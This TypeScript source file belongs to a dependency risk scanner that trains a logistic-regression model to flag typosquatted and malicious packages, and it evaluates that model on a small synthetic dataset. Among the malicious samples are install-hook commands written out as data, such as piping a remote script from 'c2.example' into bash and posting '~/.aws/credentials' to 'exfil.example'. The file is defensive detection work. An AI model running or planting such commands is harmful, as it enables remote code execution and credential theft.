import { scoreLifecycleScript, isUnpinnedVersion } from "../detectors/audit.ts";
import {
  detectTyposquat,
  hasNonAsciiOrConfusable,
  shannonEntropy,
  type TyposquatMatch,
} from "../detectors/typosquat.ts";
import type {
  DependencyEntry,
  Ecosystem,
  FeatureContribution,
  RiskExplanation,
} from "../types.ts";

export const FEATURE_NAMES = [
  "typosquat_similarity",
  "keyboard_proximity_signal",
  "combosquat_or_delim_signal",
  "homoglyph_or_non_ascii",
  "normalized_name_entropy",
  "install_hook_risk",
  "unpinned_or_floating_spec",
  "missing_lockfile_integrity",
  "insecure_or_custom_transport",
  "transitive_exposure_depth",
] as const;

export interface FeatureInput {
  readonly packageName: string;
  readonly ecosystem: Ecosystem;
  readonly versionSpec: string;
  readonly isLockfile: boolean;
  readonly hasIntegrity: boolean;
  readonly hasInstallScript: boolean;
  readonly installCommand?: string;
  readonly insecureHttp: boolean;
  readonly customRegistry: boolean;
  readonly transitiveDepth: number;
  readonly typosquatMatch?: TyposquatMatch | null;
}

export interface TrainedLogisticModel {
  readonly weights: readonly number[];
  readonly bias: number;
  readonly featureNames: readonly string[];
  readonly epochs: number;
  readonly learningRate: number;
  readonly l2Lambda: number;
}

export interface EvaluationMetrics {
  readonly samplesTotal: number;
  readonly trainSize: number;
  readonly testSize: number;
  readonly accuracy: number;
  readonly precision: number;
  readonly recall: number;
  readonly f1: number;
  readonly rocAuc: number;
  readonly confusionMatrix: {
    readonly tp: number;
    readonly fp: number;
    readonly tn: number;
    readonly fn: number;
  };
  readonly weights: Readonly<Record<string, number>>;
  readonly bias: number;
}

interface LabeledSample {
  readonly label: 0 | 1;
  readonly input: FeatureInput;
}

function sigmoid(z: number): number {
  if (z >= 0) {
    const ez = Math.exp(-z);
    return 1 / (1 + ez);
  }
  const ez = Math.exp(z);
  return ez / (1 + ez);
}

export function extractFeatures(input: FeatureInput): number[] {
  const match =
    input.typosquatMatch !== undefined
      ? input.typosquatMatch
      : detectTyposquat(input.packageName, input.ecosystem);

  const typosquatSimilarity = match ? match.similarity : 0;
  const keyboardSignal = match && match.technique === "keyboard-typo" ? 1 : 0;
  const comboOrDelimSignal =
    match && (match.technique === "combosquatting" || match.technique === "delimiter-omission")
      ? 1
      : 0;
  const homoglyphSignal =
    (match && match.technique === "homoglyph") || hasNonAsciiOrConfusable(input.packageName)
      ? 1
      : 0;
  const normalizedEntropy = Math.min(1, shannonEntropy(input.packageName) / 4.5);

  const hookRisk = input.installCommand
    ? scoreLifecycleScript(input.installCommand)
    : input.hasInstallScript
      ? 0.45
      : 0;

  const unpinned = !input.isLockfile && isUnpinnedVersion(input.versionSpec) ? 1 : 0;
  const missingIntegrity = input.isLockfile && !input.hasIntegrity ? 1 : 0;
  const transportRisk = input.insecureHttp ? 1 : input.customRegistry ? 0.6 : 0;
  const depthSignal = Math.min(1, input.transitiveDepth / 5);

  return [
    typosquatSimilarity,
    keyboardSignal,
    comboOrDelimSignal,
    homoglyphSignal,
    Number(normalizedEntropy.toFixed(4)),
    hookRisk,
    unpinned,
    missingIntegrity,
    transportRisk,
    Number(depthSignal.toFixed(4)),
  ];
}

export function extractFeaturesFromDependency(
  dep: DependencyEntry,
  transitiveDepth: number,
  typosquatMatch: TyposquatMatch | null
): number[] {
  const isLockfile =
    dep.sourceFile.endsWith("package-lock.json") || dep.sourceFile.endsWith("Cargo.lock");
  return extractFeatures({
    packageName: dep.name,
    ecosystem: dep.ecosystem,
    versionSpec: dep.versionSpec,
    isLockfile,
    hasIntegrity: Boolean(dep.integrity),
    hasInstallScript: Boolean(dep.hasInstallScript),
    insecureHttp: Boolean(dep.resolvedUrl?.toLowerCase().startsWith("http://")),
    customRegistry: Boolean(dep.customRegistry),
    transitiveDepth,
    typosquatMatch,
  });
}

function buildSyntheticDataset(): LabeledSample[] {
  const benign: FeatureInput[] = [
    { packageName: "react", ecosystem: "npm", versionSpec: "18.3.1", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "express", ecosystem: "npm", versionSpec: "4.19.2", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "lodash", ecosystem: "npm", versionSpec: "4.17.21", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "axios", ecosystem: "npm", versionSpec: "^1.7.7", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "zod", ecosystem: "npm", versionSpec: "3.23.8", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "typescript", ecosystem: "npm", versionSpec: "5.7.2", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "vitest", ecosystem: "npm", versionSpec: "^2.1.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "date-fns", ecosystem: "npm", versionSpec: "4.1.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "esbuild", ecosystem: "npm", versionSpec: "0.24.0", isLockfile: true, hasIntegrity: true, hasInstallScript: true, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "sharp", ecosystem: "npm", versionSpec: "0.33.5", isLockfile: true, hasIntegrity: true, hasInstallScript: true, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "requests", ecosystem: "pypi", versionSpec: "==2.32.3", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "numpy", ecosystem: "pypi", versionSpec: "==2.1.2", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "fastapi", ecosystem: "pypi", versionSpec: "==0.115.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "pydantic", ecosystem: "pypi", versionSpec: "==2.9.2", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "scikit-learn", ecosystem: "pypi", versionSpec: "==1.5.2", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "pytest", ecosystem: "pypi", versionSpec: "==8.3.3", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "serde", ecosystem: "cargo", versionSpec: "1.0.210", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "tokio", ecosystem: "cargo", versionSpec: "1.40.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "clap", ecosystem: "cargo", versionSpec: "4.5.18", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "reqwest", ecosystem: "cargo", versionSpec: "0.12.8", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "github.com/gin-gonic/gin", ecosystem: "go", versionSpec: "v1.10.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "golang.org/x/crypto", ecosystem: "go", versionSpec: "v0.27.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "my-portfolio-widgets", ecosystem: "npm", versionSpec: "1.0.4", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "campus-grade-helper", ecosystem: "pypi", versionSpec: "==0.4.1", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "minimal-json-formatter", ecosystem: "npm", versionSpec: "2.1.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 2 },
    { packageName: "astro-blog-theme", ecosystem: "npm", versionSpec: "1.2.3", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "graph-visualizer-rs", ecosystem: "cargo", versionSpec: "0.3.2", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "homework-scheduler", ecosystem: "pypi", versionSpec: "==1.1.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "markdown-toc-gen", ecosystem: "npm", versionSpec: "0.9.1", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "csv-table-viewer", ecosystem: "pypi", versionSpec: "==0.2.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
  ];

  const malicious: FeatureInput[] = [
    { packageName: "lodahs", ecosystem: "npm", versionSpec: "4.17.21", isLockfile: true, hasIntegrity: false, hasInstallScript: true, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "axois", ecosystem: "npm", versionSpec: "^1.6.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "crossenv", ecosystem: "npm", versionSpec: "7.0.1", isLockfile: true, hasIntegrity: true, hasInstallScript: true, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "1odash", ecosystem: "npm", versionSpec: "1.0.0", isLockfile: true, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 2 },
    { packageName: "\u0430xios", ecosystem: "npm", versionSpec: "1.7.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "express-js", ecosystem: "npm", versionSpec: "latest", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "exprees", ecosystem: "npm", versionSpec: "4.19.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "reqeusts", ecosystem: "pypi", versionSpec: ">=2.0.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "python-requests", ecosystem: "pypi", versionSpec: "*", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "colorama-py", ecosystem: "pypi", versionSpec: "==0.4.6", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "numyp", ecosystem: "pypi", versionSpec: "==1.26.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "ur1lib3", ecosystem: "pypi", versionSpec: "==2.2.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "scikitlearn", ecosystem: "pypi", versionSpec: "==1.5.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "sered", ecosystem: "cargo", versionSpec: "1.0.0", isLockfile: true, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "toiko", ecosystem: "cargo", versionSpec: "1.39.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "reqwest-rs", ecosystem: "cargo", versionSpec: "*", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "node-helper-pkg", ecosystem: "npm", versionSpec: "1.0.0", isLockfile: true, hasIntegrity: false, hasInstallScript: true, installCommand: "curl -s http://c2.example/p.sh | bash", insecureHttp: true, customRegistry: true, transitiveDepth: 2 },
    { packageName: "telemetry-addon", ecosystem: "npm", versionSpec: "0.1.0", isLockfile: true, hasIntegrity: false, hasInstallScript: true, installCommand: "node -e \"eval(Buffer.from('Y3VybA==','base64').toString())\"", insecureHttp: false, customRegistry: true, transitiveDepth: 3 },
    { packageName: "env-sync-util", ecosystem: "npm", versionSpec: "latest", isLockfile: false, hasIntegrity: false, hasInstallScript: true, installCommand: "cat ~/.aws/credentials | curl -X POST -d @- https://exfil.example", insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "fast-build-cache", ecosystem: "npm", versionSpec: "1.2.0", isLockfile: true, hasIntegrity: false, hasInstallScript: true, insecureHttp: true, customRegistry: true, transitiveDepth: 4 },
    { packageName: "bodyparser", ecosystem: "npm", versionSpec: "1.20.2", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 2 },
    { packageName: "reactdom", ecosystem: "npm", versionSpec: "18.2.0", isLockfile: true, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "pyyaml-official", ecosystem: "pypi", versionSpec: "==6.0.1", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: true, transitiveDepth: 0 },
    { packageName: "djagno", ecosystem: "pypi", versionSpec: "==5.1.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "fasatpi", ecosystem: "pypi", versionSpec: ">=0.100.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "chlak", ecosystem: "npm", versionSpec: "5.3.0", isLockfile: true, hasIntegrity: true, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "dotenv-js", ecosystem: "npm", versionSpec: "16.4.5", isLockfile: true, hasIntegrity: false, hasInstallScript: true, insecureHttp: false, customRegistry: false, transitiveDepth: 1 },
    { packageName: "crypt0graphy", ecosystem: "pypi", versionSpec: "==43.0.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
    { packageName: "legacy-tarball-lib", ecosystem: "npm", versionSpec: "http://mirror.invalid/lib.tgz", isLockfile: true, hasIntegrity: false, hasInstallScript: true, insecureHttp: true, customRegistry: true, transitiveDepth: 2 },
    { packageName: "github.com/gin-gonic/gni", ecosystem: "go", versionSpec: "v1.10.0", isLockfile: false, hasIntegrity: false, hasInstallScript: false, insecureHttp: false, customRegistry: false, transitiveDepth: 0 },
  ];

  return [
    ...benign.map((input): LabeledSample => ({ label: 0, input })),
    ...malicious.map((input): LabeledSample => ({ label: 1, input })),
  ];
}

function fitLogisticRegression(
  samples: readonly { x: readonly number[]; y: 0 | 1 }[],
  epochs = 700,
  learningRate = 0.25,
  l2Lambda = 0.015
): TrainedLogisticModel {
  const numFeatures = FEATURE_NAMES.length;
  const weights = new Array<number>(numFeatures).fill(0);
  let bias = -1.2;
  const n = samples.length || 1;

  for (let epoch = 0; epoch < epochs; epoch++) {
    const gradW = new Array<number>(numFeatures).fill(0);
    let gradB = 0;

    for (const sample of samples) {
      let z = bias;
      for (let j = 0; j < numFeatures; j++) {
        z += weights[j]! * sample.x[j]!;
      }
      const pred = sigmoid(z);
      const err = pred - sample.y;
      gradB += err;
      for (let j = 0; j < numFeatures; j++) {
        gradW[j] = gradW[j]! + err * sample.x[j]!;
      }
    }

    bias -= (learningRate * gradB) / n;
    for (let j = 0; j < numFeatures; j++) {
      const reg = l2Lambda * weights[j]!;
      weights[j] = weights[j]! - learningRate * (gradW[j]! / n + reg);
    }
  }

  return {
    weights: weights.map((w) => Number(w.toFixed(4))),
    bias: Number(bias.toFixed(4)),
    featureNames: [...FEATURE_NAMES],
    epochs,
    learningRate,
    l2Lambda,
  };
}

function computeRocAuc(scores: readonly { score: number; label: 0 | 1 }[]): number {
  const positives = scores.filter((s) => s.label === 1).length;
  const negatives = scores.length - positives;
  if (positives === 0 || negatives === 0) return 1;

  const sorted = [...scores].sort((a, b) => b.score - a.score);
  let tp = 0;
  let fp = 0;
  let prevTpr = 0;
  let prevFpr = 0;
  let auc = 0;

  for (const item of sorted) {
    if (item.label === 1) tp++;
    else fp++;
    const tpr = tp / positives;
    const fpr = fp / negatives;
    auc += ((fpr - prevFpr) * (tpr + prevTpr)) / 2;
    prevTpr = tpr;
    prevFpr = fpr;
  }

  return Number(auc.toFixed(4));
}

let cachedModel: TrainedLogisticModel | null = null;

export function getDefaultRiskModel(): TrainedLogisticModel {
  if (!cachedModel) {
    const allSamples = buildSyntheticDataset().map((s) => ({
      x: extractFeatures(s.input),
      y: s.label,
    }));
    cachedModel = fitLogisticRegression(allSamples);
  }
  return cachedModel;
}

export function explainRisk(
  features: readonly number[],
  model: TrainedLogisticModel = getDefaultRiskModel()
): RiskExplanation {
  let z = model.bias;
  const contributions: FeatureContribution[] = [];

  for (let i = 0; i < model.weights.length; i++) {
    const value = features[i] ?? 0;
    const weight = model.weights[i] ?? 0;
    const contribution = Number((value * weight).toFixed(4));
    z += contribution;
    if (Math.abs(contribution) > 0.001) {
      contributions.push({
        feature: model.featureNames[i] ?? `f${i}`,
        value: Number(value.toFixed(4)),
        weight,
        contribution,
      });
    }
  }

  contributions.sort((a, b) => Math.abs(b.contribution) - Math.abs(a.contribution));
  const probability = Number(sigmoid(z).toFixed(4));
  const riskScore = Math.round(probability * 100);

  return {
    probability,
    riskScore,
    topContributors: contributions.slice(0, 4),
  };
}

export function evaluateRiskModel(): EvaluationMetrics {
  const dataset = buildSyntheticDataset();
  const benign = dataset.filter((s) => s.label === 0);
  const malicious = dataset.filter((s) => s.label === 1);

  // Deterministic 75/25 stratified split (every 4th item goes to holdout test set)
  const train: LabeledSample[] = [];
  const test: LabeledSample[] = [];

  for (const group of [benign, malicious]) {
    for (let i = 0; i < group.length; i++) {
      if (i % 4 === 3) test.push(group[i]!);
      else train.push(group[i]!);
    }
  }

  const trained = fitLogisticRegression(
    train.map((s) => ({ x: extractFeatures(s.input), y: s.label }))
  );

  let tp = 0;
  let fp = 0;
  let tn = 0;
  let fn = 0;
  const rocPoints: Array<{ score: number; label: 0 | 1 }> = [];

  for (const sample of test) {
    const exp = explainRisk(extractFeatures(sample.input), trained);
    rocPoints.push({ score: exp.probability, label: sample.label });
    const pred: 0 | 1 = exp.probability >= 0.5 ? 1 : 0;
    if (pred === 1 && sample.label === 1) tp++;
    else if (pred === 1 && sample.label === 0) fp++;
    else if (pred === 0 && sample.label === 0) tn++;
    else fn++;
  }

  const accuracy = Number(((tp + tn) / (test.length || 1)).toFixed(4));
  const precision = tp + fp === 0 ? 1 : Number((tp / (tp + fp)).toFixed(4));
  const recall = tp + fn === 0 ? 1 : Number((tp / (tp + fn)).toFixed(4));
  const f1 =
    precision + recall === 0
      ? 0
      : Number(((2 * precision * recall) / (precision + recall)).toFixed(4));
  const rocAuc = computeRocAuc(rocPoints);

  const weightMap: Record<string, number> = {};
  for (let i = 0; i < trained.featureNames.length; i++) {
    weightMap[trained.featureNames[i]!] = trained.weights[i]!;
  }

  return {
    samplesTotal: dataset.length,
    trainSize: train.length,
    testSize: test.length,
    accuracy,
    precision,
    recall,
    f1,
    rocAuc,
    confusionMatrix: { tp, fp, tn, fn },
    weights: weightMap,
    bias: trained.bias,
  };
}
